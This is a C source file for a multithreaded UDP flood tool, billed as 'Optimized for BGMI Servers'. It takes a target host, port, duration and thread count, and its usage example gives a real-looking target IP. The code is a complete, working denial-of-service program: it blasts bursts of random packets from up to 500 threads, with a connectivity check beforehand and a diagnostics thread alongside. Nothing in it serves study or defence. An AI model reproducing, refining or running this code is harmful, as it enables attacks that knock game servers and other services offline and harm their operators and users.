#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <ctype.h>
#include <sys/socket.h>
#include <netdb.h>
#include <errno.h>

// ANSI Color Codes
#define RED     "\x1b[31m"
#define GREEN   "\x1b[32m"
#define YELLOW  "\x1b[33m"
#define BLUE    "\x1b[34m"
#define MAGENTA "\x1b[35m"
#define CYAN    "\x1b[36m"
#define RESET   "\x1b[0m"

// Configuration - Tune these for your VPS
#define PAYLOAD_SIZE 512       // Smaller packets = more efficient
#define THREAD_DELAY 100000    // 100μs between sends (microseconds)
#define BURST_SIZE 10          // Packets per burst
#define MAX_RETRIES 5          // Socket error retries
#define DIAGNOSTIC_INTERVAL 5  // Seconds between diagnostic checks

// Simplified watermark
const char *watermark = 
    CYAN "**************************************\n"
    "** UDP Flood Tool - Reliable Edition **\n"
    "**   Optimized for BGMI Servers      **\n"
    "**************************************\n" RESET;

void show_watermark() {
    printf("%s", watermark);
}

void usage(const char *name) {
    printf(RED "Usage: %s <HOST> <PORT> <TIME> <THREADS>\n" RESET, name);
    printf(YELLOW "Example: %s 20.204.19.56 10094 60 20\n" RESET, name);
    exit(1);
}

// Network verification
int verify_connectivity(const char *ip, int port) {
    printf(GREEN "Verifying network connectivity to %s:%d...\n" RESET, ip, port);
    
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) {
        perror(RED "Socket creation failed");
        return 0;
    }
    
    // Set 3-second timeout
    struct timeval tv;
    tv.tv_sec = 3;
    tv.tv_usec = 0;
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    
    struct sockaddr_in server;
    server.sin_family = AF_INET;
    server.sin_port = htons(port);
    server.sin_addr.s_addr = inet_addr(ip);
    
    // Send test packet
    char test_packet[] = "TEST";
    if (sendto(sock, test_packet, sizeof(test_packet), 0, 
              (struct sockaddr *)&server, sizeof(server)) < 0) {
        perror(RED "Send test failed");
        close(sock);
        return 0;
    }
    
    printf(GREEN "Sent test packet. Checking response...\n" RESET);
    
    // Check for ICMP unreachable (non-blocking)
    char buffer[128];
    socklen_t len = sizeof(server);
    if (recvfrom(sock, buffer, sizeof(buffer), MSG_DONTWAIT, 
                (struct sockaddr *)&server, &len) < 0) {
        if (errno == EAGAIN || errno == EWOULDBLOCK) {
            printf(GREEN "Target is accepting packets (no error response)\n" RESET);
        } else {
            perror(YELLOW "Received error response");
        }
    } else {
        printf(GREEN "Received response from target\n" RESET);
    }
    
    close(sock);
    return 1;
}

struct thread_data {
    char *ip;
    int port;
    time_t end_time;
    int thread_id;
    volatile int *running;
};

// Attack function with error recovery
void *attack(void *arg) {
    struct thread_data *data = (struct thread_data *)arg;
    int sock = -1;
    int retries = 0;
    struct sockaddr_in server_addr;
    
    printf(MAGENTA "[Thread %d] Starting attack on %s:%d\n" RESET, 
           data->thread_id, data->ip, data->port);
    
    while (*data->running && time(NULL) < data->end_time && retries < MAX_RETRIES) {
        // Create socket if needed
        if (sock < 0) {
            sock = socket(AF_INET, SOCK_DGRAM, 0);
            if (sock < 0) {
                fprintf(stderr, RED "[Thread %d] Socket failed: %s\n" RESET, 
                        data->thread_id, strerror(errno));
                retries++;
                sleep(1);
                continue;
            }
            
            // Set socket buffer size (1MB)
            int buf_size = 1024 * 1024;
            setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &buf_size, sizeof(buf_size));
        }
        
        memset(&server_addr, 0, sizeof(server_addr));
        server_addr.sin_family = AF_INET;
        server_addr.sin_port = htons(data->port);
        server_addr.sin_addr.s_addr = inet_addr(data->ip);
        
        // Create random payload
        char payload[PAYLOAD_SIZE];
        for (int i = 0; i < PAYLOAD_SIZE; i++) {
            payload[i] = rand() % 256;
        }
        
        // Send burst of packets
        for (int i = 0; i < BURST_SIZE; i++) {
            if (sendto(sock, payload, PAYLOAD_SIZE, 0, 
                      (struct sockaddr *)&server_addr, sizeof(server_addr)) < 0) {
                fprintf(stderr, RED "[Thread %d] Send failed: %s\n" RESET, 
                        data->thread_id, strerror(errno));
                close(sock);
                sock = -1;
                retries++;
                break;
            }
            
            // Regulate sending speed
            usleep(THREAD_DELAY);
        }
    }
    
    if (sock >= 0) close(sock);
    
    if (retries >= MAX_RETRIES) {
        fprintf(stderr, RED "[Thread %d] Terminated after %d errors\n" RESET, 
                data->thread_id, retries);
    } else {
        printf(CYAN "[Thread %d] Finished successfully\n" RESET, data->thread_id);
    }
    
    free(data);
    return NULL;
}

// Diagnostic thread
void *diagnostic_thread(void *arg) {
    volatile int *running = (volatile int *)arg;
    time_t start = time(NULL);
    
    while (*running) {
        time_t now = time(NULL);
        int elapsed = (int)(now - start);
        
        printf(YELLOW "\n[DIAGNOSTIC] Runtime: %ds | Threads active: %d\n" RESET, 
               elapsed, *running);
        
        // Run network test every interval
        if (elapsed % DIAGNOSTIC_INTERVAL == 0) {
            printf(YELLOW "[DIAGNOSTIC] Running network self-test...\n" RESET);
            system("ping -c 2 8.8.8.8");
            printf(YELLOW "[DIAGNOSTIC] Checking processes...\n" RESET);
            system("ps aux | grep bgmi");
        }
        
        sleep(1);
    }
    return NULL;
}

int main(int argc, char *argv[]) {
    show_watermark();

    if (argc != 5) {
        usage(argv[0]);
    }

    char *ip = argv[1];
    int port = atoi(argv[2]);
    int duration = atoi(argv[3]);
    int thread_count = atoi(argv[4]);
    time_t end_time = time(NULL) + duration;
    
    // Verify input
    if (port <= 0 || port > 65535) {
        fprintf(stderr, RED "Invalid port number\n" RESET);
        return 1;
    }
    
    if (duration <= 0) {
        fprintf(stderr, RED "Duration must be positive\n" RESET);
        return 1;
    }
    
    if (thread_count <= 0 || thread_count > 500) {
        fprintf(stderr, RED "Thread count must be 1-500\n" RESET);
        return 1;
    }
    
    printf(BLUE "\nTarget: %s:%d | Duration: %ds | Threads: %d\n" RESET,
           ip, port, duration, thread_count);
    
    // Verify network connectivity
    if (!verify_connectivity(ip, port)) {
        fprintf(stderr, RED "\nNetwork verification failed! Check:\n" RESET);
        fprintf(stderr, YELLOW "1. VPS firewall rules (sudo ufw status)\n");
        fprintf(stderr, "2. Target server status\n");
        fprintf(stderr, "3. Network connectivity (ping %s)\n" RESET, ip);
        return 1;
    }
    
    printf(GREEN "\nNetwork verification successful. Starting attack...\n" RESET);
    
    pthread_t threads[thread_count];
    volatile int running_threads = thread_count;
    pthread_t diag_tid;
    
    // Start diagnostic thread
    pthread_create(&diag_tid, NULL, diagnostic_thread, (void *)&running_threads);
    
    // Create attack threads
    for (int i = 0; i < thread_count; i++) {
        struct thread_data *data = malloc(sizeof(struct thread_data));
        if (!data) {
            perror("Memory allocation failed");
            continue;
        }
        
        data->ip = ip;
        data->port = port;
        data->end_time = end_time;
        data->thread_id = i + 1;
        data->running = &running_threads;
        
        if (pthread_create(&threads[i], NULL, attack, data) != 0) {
            perror("Thread creation failed");
            free(data);
            running_threads--;
        }
        
        // Stagger thread creation
        usleep(5000); // 5ms
    }
    
    printf(GREEN "\nLaunched %d attack threads\n" RESET, running_threads);
    
    // Wait for threads to finish
    for (int i = 0; i < thread_count; i++) {
        if (threads[i]) {
            pthread_join(threads[i], NULL);
            running_threads--;
        }
    }
    
    // Stop diagnostic thread
    int *running_ptr = (int *)&running_threads;
    *running_ptr = 0;
    pthread_join(diag_tid, NULL);
    
    printf(CYAN "\nAttack completed. Total runtime: %ld seconds\n" RESET, time(NULL) - (end_time - duration));
    
    // Final diagnostics
    printf(YELLOW "\n[FINAL DIAGNOSTICS]\n");
    printf("1. Check target server status\n");
    printf("2. Verify traffic with: sudo tcpdump -i any dst host %s\n", ip);
    printf("3. Review system logs: dmesg | tail -20\n" RESET);
    
    return 0;
}